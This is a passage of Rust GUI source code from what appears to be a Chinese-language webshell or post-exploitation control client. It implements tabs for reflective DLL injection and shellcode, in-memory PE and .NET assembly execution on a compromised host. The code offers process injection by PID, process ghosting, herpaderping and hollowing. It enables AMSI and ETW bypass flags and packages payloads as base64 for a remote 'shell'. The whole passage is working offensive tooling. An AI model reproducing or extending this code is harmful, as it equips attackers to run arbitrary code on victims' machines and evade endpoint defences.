    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<ReflectiveDllState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                    st.console = format_console_result("reflective_dll", &v);
                    st.show_raw = false;
                }
                Err(e) => {
                    let msg = format!("反射 DLL 注入失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }

    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let (loading_now, has_file_now) = {
        let st = state
            .workbench_store
            .get_or_default::<ReflectiveDllState>(shell_id);
        (
            st.pending.is_some(),
            !st.local_path.trim().is_empty() && st.file_size != Some(0),
        )
    };
    if !loading_now
        && has_file_now
        && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter))
    {
        do_inject = true;
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<ReflectiveDllState>(shell_id);
        let loading = st.pending.is_some();
        let has_file = !st.local_path.trim().is_empty() && st.file_size != Some(0);
        ui.horizontal(|ui| {
            if underline_tab(
                ui,
                &palette,
                "reflective_dll_x64",
                st.arch == "reflective_dll_x64",
            )
            .clicked()
            {
                st.arch = "reflective_dll_x64".to_string();
            }
            if underline_tab(
                ui,
                &palette,
                "reflective_dll_x86",
                st.arch == "reflective_dll_x86",
            )
            .clicked()
            {
                st.arch = "reflective_dll_x86".to_string();
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                let inject_resp = ui
                    .add_enabled_ui(has_file && !loading, |ui| {
                        primary_button(ui, &palette, "注入 / 执行 (Ctrl+Enter)")
                    })
                    .inner
                    .on_hover_text("注入并执行 DLL (Ctrl+Enter)")
                    .on_disabled_hover_text(if !has_file {
                        "请先选择本地 .dll 文件"
                    } else {
                        "正在执行反射 DLL 注入..."
                    });
                if inject_resp.clicked() {
                    do_inject = true;
                }
                if loading {
                    if secondary_button(ui, &palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                }
            });
        });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<ReflectiveDllState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前反射 DLL 请求");
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    let shell_runtime = state.find_shell(shell_id).map(|s| s.runtime);
    render_native_runtime_warning_strip(ui, &palette, shell_runtime);

    {
        let st = state
            .workbench_store
            .get_or_default::<ReflectiveDllState>(shell_id);
        let mut picked_new: Option<String> = None;
        let mut validate_now = false;
        plugin_form_strip(ui, &palette, |ui| {
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "DLL 路径:");
                form_input(
                    ui,
                    &mut st.local_path,
                    330.0,
                    "选择或输入本地 .dll 文件路径",
                );
                if secondary_button(ui, &palette, "选择本地 .dll 文件").clicked() {
                    if let Some(p) = rfd::FileDialog::new()
                        .add_filter("DLL", &["dll", "bin"])
                        .pick_file()
                    {
                        picked_new = Some(p.display().to_string());
                    }
                }
                if ui
                    .add_enabled_ui(!st.local_path.trim().is_empty(), |ui| {
                        secondary_button(ui, &palette, "校验魔数")
                    })
                    .inner
                    .clicked()
                {
                    validate_now = true;
                }
                if st.local_path.trim().is_empty() {
                    status_badge(ui, &palette, "未选择文件", BadgeTone::Neutral);
                }
                if let Some(sz) = st.file_size {
                    ui.label(
                        RichText::new(format_bytes(sz))
                            .monospace()
                            .size(metrics::FONT_SM)
                            .color(palette.text_muted),
                    );
                }
            });
            if let Some(hdr) = st.inspected_header.as_deref() {
                let label = inspect_pe_header(hdr);
                let (tone, mismatch) = pe_inspect_tone(hdr, &st.arch);
                ui.horizontal_wrapped(|ui| {
                    status_badge(ui, &palette, label, tone);
                    if let Some(target) = mismatch {
                        if secondary_button(ui, &palette, &format!("切换为 {target}")).clicked()
                        {
                            st.arch = if target == "x86" {
                                "reflective_dll_x86".to_string()
                            } else {
                                "reflective_dll_x64".to_string()
                            };
                        }
                    }
                });
            }
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "调用方法:");
                form_input(ui, &mut st.method, 110.0, "inject");
                form_label(ui, &palette, "目标 PID (0=当前):");
                ui.add(egui::DragValue::new(&mut st.pid).range(0..=u32::MAX));
                form_label(ui, &palette, "导出函数:");
                form_input(ui, &mut st.export_fn, 150.0, "ReflectiveLoader");
                form_label(ui, &palette, "命令参数:");
                form_input(ui, &mut st.args_str, 240.0, "可选命令行参数");
            });
        });
        if let Some(path) = picked_new {
            load_dll_file(st, &path);
        } else if validate_now {
            let path = st.local_path.clone();
            load_dll_file(st, &path);
        }
    }

    Frame::NONE
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let console_h = ui.available_height().max(240.0);
            let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
                let st = state
                    .workbench_store
                    .get_or_default::<ReflectiveDllState>(shell_id);
                (
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                    st.last_elapsed_ms,
                    st.last_meta.clone(),
                    std::mem::take(&mut st.console),
                    std::mem::take(&mut st.output),
                    st.show_raw,
                    st.error.take(),
                )
            };
            render_console_pane(
                ui,
                &palette,
                state,
                &format!("rdll_out_{shell_id}"),
                loading,
                tid.as_deref(),
                elapsed,
                meta.as_deref(),
                console_h,
                &mut console,
                &mut raw,
                &mut show_raw,
                &mut err,
            );
            let st = state
                .workbench_store
                .get_or_default::<ReflectiveDllState>(shell_id);
            st.console = console;
            st.output = raw;
            st.show_raw = show_raw;
            st.error = err;
        });

    if do_inject {
        let st = state
            .workbench_store
            .get_or_default::<ReflectiveDllState>(shell_id);
        let path = if !st.local_path.is_empty() {
            Some(PathBuf::from(st.local_path.trim()))
        } else {
            None
        };
        match path {
            Some(p) => match std::fs::read(&p) {
                Ok(bytes) => {
                    st.file_size = Some(bytes.len() as u64);
                    st.inspected_header = Some(take_header_sample(&bytes));
                    let b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
                    st.error = None;
                    st.last_meta = Some(format!("{} · pid={}", st.arch, st.pid));
                    st.started_at = Some(Instant::now());
                    st.pending = Some(backend.invoke_module(
                        shell_id,
                        st.arch.clone(),
                        build_module_params(
                            &st.method,
                            json!({
                                "dllBytes": b64,
                                "pid": st.pid,
                                "export": st.export_fn.trim(),
                                "args": st.args_str.trim(),
                            }),
                        ),
                    ));
                }
                Err(e) => st.error = Some(format!("读取 DLL 文件失败: {e}")),
            },
            None => st.error = Some("请选择本地 DLL 文件".to_string()),
        }
    }
}

// ---------------------------------------------------------------------------
// 2b. ShellcodeLoaderTab
// ---------------------------------------------------------------------------

const SHELLCODE_MODES: &[&str] = &["local", "spawn", "pid"];
const SHELLCODE_INPUT_KINDS: &[&str] = &["auto", "raw", "pe", "dotnet"];
/// Glutton CSharpToolsTab-equivalent native PE execution modes (process_inject module).
const PE_EXEC_MODES: &[(&str, &str)] = &[
    ("spawn", "spawn · 子进程"),
    ("ghost", "ghost · Process Ghosting"),
    ("herpaderp", "herpaderp · Herpaderping"),
    ("hollow", "hollow · Process Hollowing"),
    ("inline", "inline · PE→Shellcode 本进程"),
    ("scrunner", "scrunner · PE→Shellcode 注入子进程"),
];
const PE_INLINE_METHODS: &[(&str, &str)] = &[
    ("create_thread", "create_thread"),
    ("callback", "callback"),
    ("section", "section"),
];
const DEFAULT_SHELLCODE_SPAWN_FILE: &str = r"C:\Windows\System32\rundll32.exe";
const MAX_SHELLCODE_WAIT_MS: u32 = 60_000;

fn le16_le(bytes: &[u8], off: usize) -> Option<u16> {
    if off + 2 > bytes.len() {
        return None;
    }
    Some(u16::from_le_bytes([bytes[off], bytes[off + 1]]))
}

fn le32_le(bytes: &[u8], off: usize) -> Option<u32> {
    if off + 4 > bytes.len() {
        return None;
    }
    Some(u32::from_le_bytes([
        bytes[off],
        bytes[off + 1],
        bytes[off + 2],
        bytes[off + 3],
    ]))
}

/// Classify raw payload bytes: already-converted `MZER` shellcode stays "raw"; `.NET`
/// assemblies (COM descriptor present) are "dotnet"; native PEs are "pe".
pub fn detect_shellcode_input_kind(bytes: &[u8]) -> &'static str {
    if bytes.len() >= 4 && &bytes[..4] == b"MZER" {
        return "raw";
    }
    if bytes.len() >= 64 && bytes[0] == b'M' && bytes[1] == b'Z' {
        if let Some(lfanew) = le32_le(bytes, 0x3c).map(|v| v as usize) {
            if lfanew > 0 && lfanew + 26 <= bytes.len() && &bytes[lfanew..lfanew + 4] == b"PE\0\0" {
                let magic = le16_le(bytes, lfanew + 24).unwrap_or(0);
                let dd = if magic == 0x20b {
                    Some(lfanew + 24 + 112)
                } else if magic == 0x10b {
                    Some(lfanew + 24 + 96)
                } else {
                    None
                };
                if let Some(dd) = dd {
                    if dd + 15 * 8 + 4 <= bytes.len()
                        && le32_le(bytes, dd + 14 * 8).unwrap_or(0) != 0
                    {
                        return "dotnet";
                    }
                }
                return "pe";
            }
        }
    }
    "raw"
}

fn decode_payload_text_bytes(payload_text: &str) -> Option<Vec<u8>> {
    let trimmed = payload_text.trim();
    if trimmed.is_empty() {
        return None;
    }
    if let Some(hex_digits) = normalize_shellcode_hex(trimmed) {
        let mut out = Vec::with_capacity(hex_digits.len() / 2);
        let bytes = hex_digits.as_bytes();
        for pair in bytes.chunks(2) {
            let hi = (pair[0] as char).to_digit(16)?;
            let lo = (pair[1] as char).to_digit(16)?;
            out.push(((hi << 4) | lo) as u8);
        }
        return Some(out);
    }
    let compact: String = trimmed.chars().filter(|c| !c.is_whitespace()).collect();
    base64::engine::general_purpose::STANDARD
        .decode(&compact)
        .ok()
}

fn normalize_shellcode_hex(raw: &str) -> Option<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return None;
    }
    let mut digits = String::new();
    for token in trimmed.split(|c: char| c.is_ascii_whitespace() || c == ',') {
        if token.is_empty() {
            continue;
        }
        let body = token
            .strip_prefix("0x")
            .or_else(|| token.strip_prefix("0X"))
            .unwrap_or(token);
        if body.is_empty() || !body.chars().all(|c| c.is_ascii_hexdigit()) {
            return None;
        }
        digits.push_str(body);
    }
    if !digits.is_empty() && digits.len().is_multiple_of(2) {
        Some(digits)
    } else {
        None
    }
}

/// Returns true when the payload text parses as even-length hex bytes (optional `0x` per token).
pub fn looks_like_shellcode_hex(raw: &str) -> bool {
    normalize_shellcode_hex(raw).is_some()
}

pub(crate) fn format_json_value_in_place(raw: &mut String, err_slot: &mut Option<String>) -> bool {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        *err_slot = Some("结果为空，无法格式化".to_string());
        return false;
    }
    match serde_json::from_str::<Value>(trimmed) {
        Ok(val) => {
            *raw = pretty_json(&val);
            *err_slot = None;
            true
        }
        Err(e) => {
            *err_slot = Some(format!("JSON 解析失败: {e}"));
            false
        }
    }
}

/// Assemble the `{shellcodeHex | shellcodeBase64, type, excuteFile, pid, readWaitTime, terminate}`
/// payload expected by the registered `shellcode` runtime module.
pub fn build_shellcode_args(
    mode: &str,
    payload_text: &str,
    local_path: &str,
    excute_file: &str,
    pid: u32,
    read_wait_ms: u32,
    terminate: bool,
) -> Result<Value, String> {
    let norm_mode = mode.trim().to_ascii_lowercase();
    if !SHELLCODE_MODES.contains(&norm_mode.as_str()) {
        return Err(format!("不支持的执行模式: {mode}"));
    }
    if norm_mode == "pid" && pid == 0 {
        return Err("pid 模式必须填写大于 0 的目标进程 PID".to_string());
    }

    let mut args = serde_json::Map::new();
    let trimmed_text = payload_text.trim();
    if !trimmed_text.is_empty() {
        if let Some(hex_digits) = normalize_shellcode_hex(trimmed_text) {
            args.insert("shellcodeHex".to_string(), Value::String(hex_digits));
        } else {
            let compact: String = trimmed_text
                .chars()
                .filter(|c| !c.is_whitespace())
                .collect();
            let decoded = base64::engine::general_purpose::STANDARD
                .decode(&compact)
                .map_err(|_| {
                    "请输入有效的 Hex（偶数个十六进制字符）或标准 Base64 Shellcode".to_string()
                })?;
            if decoded.is_empty() {
                return Err("Shellcode 内容不能为空".to_string());
            }
            args.insert("shellcodeBase64".to_string(), Value::String(compact));
        }
    } else if !local_path.trim().is_empty() {
        let bytes = std::fs::read(local_path.trim())
            .map_err(|e| format!("读取本地 Shellcode 失败: {e}"))?;
        if bytes.is_empty() {
            return Err("所选 Shellcode 文件为空".to_string());
        }
        let b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
        args.insert("shellcodeBase64".to_string(), Value::String(b64));
    } else {
        return Err("请输入 Shellcode (Hex/Base64) 或选择本地文件".to_string());
    }

    let exe_val = if norm_mode == "spawn" {
        let trimmed_exe = excute_file.trim();
        if trimmed_exe.is_empty() {
            DEFAULT_SHELLCODE_SPAWN_FILE.to_string()
        } else {
            trimmed_exe.to_string()
        }
    } else {
        String::new()
    };
    let pid_val = if norm_mode == "pid" { pid } else { 0 };
    let wait_val = read_wait_ms.min(MAX_SHELLCODE_WAIT_MS);
    let term_val = norm_mode == "spawn" && terminate;

    args.insert("type".to_string(), Value::String(norm_mode));
    args.insert("excuteFile".to_string(), Value::String(exe_val));
    args.insert("pid".to_string(), Value::from(pid_val));
    args.insert("readWaitTime".to_string(), Value::from(wait_val));
    args.insert("terminate".to_string(), Value::Bool(term_val));
    Ok(Value::Object(args))
}

/// Extra conversion options shown when the input is a PE or .NET assembly.
pub struct ShellcodeConvertOptions<'a> {
    pub input_kind: &'a str,
    pub command_line: &'a str,
    pub is64: bool,
    pub bypass_amsi: bool,
    pub bypass_etw: bool,
}

impl Default for ShellcodeConvertOptions<'_> {
    fn default() -> Self {
        Self {
            input_kind: "auto",
            command_line: "",
            is64: true,
            bypass_amsi: true,
            bypass_etw: false,
        }
    }
}

/// Build the module args supporting all three input families:
///   - raw shellcode (hex/base64): `shellcodeHex` / `shellcodeBase64`
///   - native PE (exe/dll): `peBase64`
///   - .NET assembly: `assemblyBase64` + commandLine/is64/bypassAmsi/bypassEtw
#[allow(clippy::too_many_arguments)]
pub fn build_shellcode_launch_args(
    mode: &str,
    payload_text: &str,
    local_path: &str,
    excute_file: &str,
    pid: u32,
    read_wait_ms: u32,
    terminate: bool,
    opts: &ShellcodeConvertOptions<'_>,
) -> Result<Value, String> {
    let norm_mode = mode.trim().to_ascii_lowercase();
    if !SHELLCODE_MODES.contains(&norm_mode.as_str()) {
        return Err(format!("不支持的执行模式: {mode}"));
    }
    if norm_mode == "pid" && pid == 0 {
        return Err("pid 模式必须填写大于 0 的目标进程 PID".to_string());
    }
    let requested_kind = opts.input_kind.trim().to_ascii_lowercase();
    if !SHELLCODE_INPUT_KINDS.contains(&requested_kind.as_str()) {
        return Err(format!("不支持的输入类型: {}", opts.input_kind));
    }

    let bytes: Vec<u8> = if !payload_text.trim().is_empty() {
        decode_payload_text_bytes(payload_text).ok_or_else(|| {
            "请输入有效的 Hex（偶数个十六进制字符）或标准 Base64 Shellcode / PE / .NET".to_string()
        })?
    } else if !local_path.trim().is_empty() {
        std::fs::read(local_path.trim()).map_err(|e| format!("读取本地文件失败: {e}"))?
    } else {
        return Err("请输入 Shellcode / PE / .NET (Hex/Base64) 或选择本地文件".to_string());
    };
    if bytes.is_empty() {
        return Err("输入内容不能为空".to_string());
    }

    let kind = match requested_kind.as_str() {
        "auto" => detect_shellcode_input_kind(&bytes),
        other => other,
    };

    let mut args = serde_json::Map::new();
    let b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
    match kind {
        "pe" => {
            args.insert("peBase64".to_string(), Value::String(b64));
        }
        "dotnet" => {
            args.insert("assemblyBase64".to_string(), Value::String(b64));
            if !opts.command_line.trim().is_empty() {
                args.insert(
                    "commandLine".to_string(),
                    Value::String(opts.command_line.trim().to_string()),
                );
            }
            args.insert("is64".to_string(), Value::Bool(opts.is64));
            args.insert("bypassAmsi".to_string(), Value::Bool(opts.bypass_amsi));
            args.insert("bypassEtw".to_string(), Value::Bool(opts.bypass_etw));
        }
        _ => {
            if !payload_text.trim().is_empty() {
                if let Some(hex_digits) = normalize_shellcode_hex(payload_text) {
                    args.insert("shellcodeHex".to_string(), Value::String(hex_digits));
                } else {
                    args.insert("shellcodeBase64".to_string(), Value::String(b64));
                }
            } else {
                args.insert("shellcodeBase64".to_string(), Value::String(b64));
            }
        }
    }

    let exe_val = if norm_mode == "spawn" {
        let trimmed_exe = excute_file.trim();
        if trimmed_exe.is_empty() {
            DEFAULT_SHELLCODE_SPAWN_FILE.to_string()
        } else {
            trimmed_exe.to_string()
        }
    } else {
        String::new()
    };
    let pid_val = if norm_mode == "pid" { pid } else { 0 };
    let wait_val = read_wait_ms.min(MAX_SHELLCODE_WAIT_MS);
    let term_val = norm_mode == "spawn" && terminate;

    args.insert("type".to_string(), Value::String(norm_mode));
    args.insert("excuteFile".to_string(), Value::String(exe_val));
    args.insert("pid".to_string(), Value::from(pid_val));
    args.insert("readWaitTime".to_string(), Value::from(wait_val));
    args.insert("terminate".to_string(), Value::Bool(term_val));
    Ok(Value::Object(args))
}

struct ShellcodeState {
    sub_tab: String,
    mode: String,
    payload_text: String,
    excute_file: String,
    pid: u32,
    read_wait_ms: u32,
    terminate: bool,
    pe_path: String,
    pe_args: String,
    pe_read_wait_ms: u32,
    pe_exec_mode: String,
    pe_inline_method: String,
    assembly_path: String,
    assembly_args: String,
    assembly_read_wait_ms: u32,
    is64: bool,
    bypass_amsi: bool,
    bypass_etw: bool,
    output: String,
    console: String,
    show_raw: bool,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for ShellcodeState {
    fn default() -> Self {
        Self {
            sub_tab: "shellcode".to_string(),
            mode: "spawn".to_string(),
            payload_text: String::new(),
            excute_file: DEFAULT_SHELLCODE_SPAWN_FILE.to_string(),
            pid: 0,
            read_wait_ms: 3000,
            terminate: false,
            pe_path: String::new(),
            pe_args: String::new(),
            pe_read_wait_ms: 7000,
            pe_exec_mode: "spawn".to_string(),
            pe_inline_method: "create_thread".to_string(),
            assembly_path: String::new(),
            assembly_args: String::new(),
            assembly_read_wait_ms: 7000,
            is64: true,
            bypass_amsi: true,
            bypass_etw: false,
            output: String::new(),
            console: String::new(),
            show_raw: false,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

const SHELLCODE_SUBTABS: &[(&str, &str)] = &[
    ("shellcode", "ShellcodeLoader"),
    ("pe", "MemoryPE"),
    ("assembly", "ExecuteAssembly"),
];

fn shell_arch_short(state: &DesktopAppState, shell_id: &str) -> &'static str {
    let arch = match state.shell_states.get(shell_id) {
        Some(crate::ui::state::TargetConnState::Online { info, .. }) => info.arch.as_str(),
        _ => "",
    };
    let lower = arch.to_ascii_lowercase();
    if lower.contains("x86") || lower.contains("i386") || lower.contains("i686") {
        "x86"
    } else {
        "x64"
    }
}

fn file_display_name(path: &str) -> &str {
    std::path::Path::new(path.trim())
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("file")
}

pub fn render_shellcode(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::ShellcodeLoader);

    let mut run_sc = false;
    let mut do_load = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                    st.console = format_console_result("shellcode", &v);
                    st.show_raw = false;
                }
                Err(e) => {
                    let msg = format!("Shellcode 执行失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }
    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let (loading_now, can_run_now) = {
        let st = state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id);
        let can_run = match st.sub_tab.as_str() {
            "pe" => !st.pe_path.trim().is_empty(),
            "assembly" => !st.assembly_path.trim().is_empty(),
            _ => !st.payload_text.trim().is_empty() && (st.mode != "pid" || st.pid > 0),
        };
        (st.pending.is_some(), can_run)
    };
    if !loading_now
        && can_run_now
        && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter))
    {
        run_sc = true;
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id);
        let loading = st.pending.is_some();
        let can_run = match st.sub_tab.as_str() {
            "pe" => !st.pe_path.trim().is_empty(),
            "assembly" => !st.assembly_path.trim().is_empty(),
            _ => !st.payload_text.trim().is_empty() && (st.mode != "pid" || st.pid > 0),
        };
        let disabled_tip = match st.sub_tab.as_str() {
            "pe" => "请先选择可执行程序路径",
            "assembly" => "请先选择 .NET 可执行程序集路径",
            _ if st.payload_text.trim().is_empty() => {
                "请输入 Shellcode (Hex/Base64) 或打开本地文件"
            }
            _ => "pid 模式必须填写大于 0 的目标进程 PID",
        };
        ui.horizontal(|ui| {
            for &(key, label) in SHELLCODE_SUBTABS {
                if underline_tab(ui, &palette, label, st.sub_tab == key).clicked() {
                    st.sub_tab = key.to_string();
                }
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                if loading {
                    if secondary_button(ui, &palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                } else {
                    let run_resp = ui
                        .add_enabled_ui(can_run, |ui| primary_button(ui, &palette, "执行 (Run)"))
                        .inner
                        .on_hover_text("执行当前载荷 (Ctrl+Enter)")
                        .on_disabled_hover_text(disabled_tip);
                    if run_resp.clicked() {
                        run_sc = true;
                    }
                    if secondary_button(ui, &palette, "加载 (Load)")
                        .on_hover_text("加载 shellcode 模块并检查 JNI 支持")
                        .clicked()
                    {
                        do_load = true;
                    }
                }
            });
        });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前 Shellcode 请求");
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    let arch_label = shell_arch_short(state, shell_id);
    let sub_tab = state
        .workbench_store
        .get_or_default::<ShellcodeState>(shell_id)
        .sub_tab
        .clone();

    match sub_tab.as_str() {
        "pe" => {
            {
                let st = state
                    .workbench_store
                    .get_or_default::<ShellcodeState>(shell_id);
                if let Some(p) = dropped_file_path(ui) {
                    st.pe_path = p;
                }
                let mut picked: Option<String> = None;
                plugin_form_strip(ui, &palette, |ui| {
                    ui.horizontal_wrapped(|ui| {
                        form_label(ui, &palette, "可执行程序路径(可拖拽):");
                        form_input(ui, &mut st.pe_path, 360.0, "本地 PE 文件路径，可直接拖入");
                        if secondary_button(ui, &palette, "选择文件").clicked() {
                            if let Some(p) = rfd::FileDialog::new()
                                .add_filter("PE Executable", &["exe", "dll", "bin"])
                                .pick_file()
                            {
                                picked = Some(p.display().to_string());
                            }
                        }
                        if st.pe_path.trim().is_empty() {
                            status_badge(ui, &palette, "未选择文件", BadgeTone::Neutral);
                        } else if let Some((label, tone)) = cached_file_badge(ui, &st.pe_path) {
                            status_badge(ui, &palette, &label, tone);
                        }
                        status_badge(
                            ui,
                            &palette,
                            &format!("Arch:{arch_label}"),
                            BadgeTone::Neutral,
                        );
                    });
                    ui.horizontal_wrapped(|ui| {
                        form_label(ui, &palette, "执行方式:");
                        egui::ComboBox::from_id_salt(("pe_exec_mode", shell_id))
                            .selected_text(
                                PE_EXEC_MODES
                                    .iter()
                                    .find(|(k, _)| *k == st.pe_exec_mode)
                                    .map(|(_, l)| *l)
                                    .unwrap_or("spawn · 子进程"),
                            )
                            .width(190.0)
                            .show_ui(ui, |ui| {
                                for &(k, label) in PE_EXEC_MODES {
                                    ui.selectable_value(&mut st.pe_exec_mode, k.to_string(), label);
                                }
                            });
                        if st.pe_exec_mode == "inline" {
                            form_label(ui, &palette, "调用方式:");
                            egui::ComboBox::from_id_salt(("pe_inline_method", shell_id))
                                .selected_text(&st.pe_inline_method)
                                .width(110.0)
                                .show_ui(ui, |ui| {
                                    for &(k, label) in PE_INLINE_METHODS {
                                        ui.selectable_value(
                                            &mut st.pe_inline_method,
                                            k.to_string(),
                                            label,
                                        );
                                    }
                                });
                        }
                        let host_tip = match st.pe_exec_mode.as_str() {
                            "ghost" | "herpaderp" => "伪装镜像路径 (fakePath)",
                            "hollow" | "scrunner" => "宿主进程路径 (如 notepad.exe)",
                            _ => "注入宿主进程 (spawn)",
                        };
                        form_label(ui, &palette, host_tip);
                        form_input(ui, &mut st.excute_file, 280.0, DEFAULT_SHELLCODE_SPAWN_FILE);
                        form_label(ui, &palette, "args:");
                        form_input(ui, &mut st.pe_args, 160.0, "附加到进程命令行");
                        form_label(ui, &palette, "readWait(ms):");
                        ui.add(
                            egui::DragValue::new(&mut st.pe_read_wait_ms)
                                .range(0..=MAX_SHELLCODE_WAIT_MS)
                                .suffix(" ms"),
                        );
                    });
                });
                if let Some(p) = picked {
                    st.pe_path = p;
                }
            }
            Frame::NONE
                .inner_margin(Margin::symmetric(10, 8))
                .show(ui, |ui| {
                    let console_h = ui.available_height().max(240.0);
                    render_shellcode_console(ui, &palette, state, shell_id, console_h);
                });
        }
        "assembly" => {
            {
                let st = state
                    .workbench_store
                    .get_or_default::<ShellcodeState>(shell_id);
                if let Some(p) = dropped_file_path(ui) {
                    st.assembly_path = p;
                }
                let mut picked: Option<String> = None;
                plugin_form_strip(ui, &palette, |ui| {
                    ui.horizontal_wrapped(|ui| {
                        form_label(ui, &palette, ".NET 可执行程序集路径(可拖拽):");
                        form_input(
                            ui,
                            &mut st.assembly_path,
                            360.0,
                            "本地 .NET 程序集路径，可直接拖入",
                        );
                        if secondary_button(ui, &palette, "选择文件").clicked() {
                            if let Some(p) = rfd::FileDialog::new()
                                .add_filter(".NET Assembly", &["exe", "dll"])
                                .pick_file()
                            {
                                picked = Some(p.display().to_string());
                            }
                        }
                        if st.assembly_path.trim().is_empty() {
                            status_badge(ui, &palette, "未选择文件", BadgeTone::Neutral);
                        } else if let Some((label, tone)) = cached_file_badge(ui, &st.assembly_path)
                        {
                            status_badge(ui, &palette, &label, tone);
                        }
                        status_badge(
                            ui,
                            &palette,
                            &format!("Arch:{arch_label}"),
                            BadgeTone::Neutral,
                        );
                    });
                    ui.horizontal_wrapped(|ui| {
                        form_label(ui, &palette, "注入进程文件:");
                        form_input(ui, &mut st.excute_file, 280.0, DEFAULT_SHELLCODE_SPAWN_FILE);
                        form_label(ui, &palette, "args:");
                        form_input(ui, &mut st.assembly_args, 200.0, "传给程序 Main 的参数");
                        ui.checkbox(&mut st.is64, "x64");
                        ui.checkbox(&mut st.bypass_amsi, "bypassAmsi");
                        ui.checkbox(&mut st.bypass_etw, "bypassEtw");
                        form_label(ui, &palette, "readWait(ms):");
                        ui.add(
                            egui::DragValue::new(&mut st.assembly_read_wait_ms)
                                .range(0..=MAX_SHELLCODE_WAIT_MS)
                                .suffix(" ms"),
                        );
                    });
                });
                if let Some(p) = picked {
                    st.assembly_path = p;
                }
            }
            Frame::NONE
                .inner_margin(Margin::symmetric(10, 8))
                .show(ui, |ui| {
                    let console_h = ui.available_height().max(240.0);
                    render_shellcode_console(ui, &palette, state, shell_id, console_h);
                });
        }
        _ => {
            {
                let st = state
                    .workbench_store
                    .get_or_default::<ShellcodeState>(shell_id);
                plugin_form_strip(ui, &palette, |ui| {
                    ui.horizontal_wrapped(|ui| {
                        form_label(ui, &palette, "注入进程文件:");
                        let spawn_enabled = st.mode == "spawn";
                        ui.add_enabled_ui(spawn_enabled, |ui| {
                            form_input(
                                ui,
                                &mut st.excute_file,
                                320.0,
                                DEFAULT_SHELLCODE_SPAWN_FILE,
                            );
                        });
                        form_label(ui, &palette, "执行方式:");
                        egui::ComboBox::from_id_salt(("sc_mode", shell_id))
                            .selected_text(&st.mode)
                            .width(96.0)
                            .show_ui(ui, |ui| {
                                for &m in SHELLCODE_MODES {
                                    ui.selectable_value(&mut st.mode, m.to_string(), m);
                                }
                            });
                        status_badge(
                            ui,
                            &palette,
                            &format!("Arch:{arch_label}"),
                            BadgeTone::Neutral,
                        );
                        form_label(ui, &palette, "readWait(ms):");
                        ui.add(
                            egui::DragValue::new(&mut st.read_wait_ms)
                                .range(0..=MAX_SHELLCODE_WAIT_MS)
                                .suffix(" ms"),
                        );
                        ui.add_enabled(
                            st.mode == "spawn",
                            egui::Checkbox::new(&mut st.terminate, "终止进程"),
                        )
                        .on_disabled_hover_text("仅 spawn 模式生效");
                    });
                    if st.mode == "pid" {
                        ui.horizontal_wrapped(|ui| {
                            form_label(ui, &palette, "目标 PID:");
                            ui.add(
                                egui::DragValue::new(&mut st.pid)
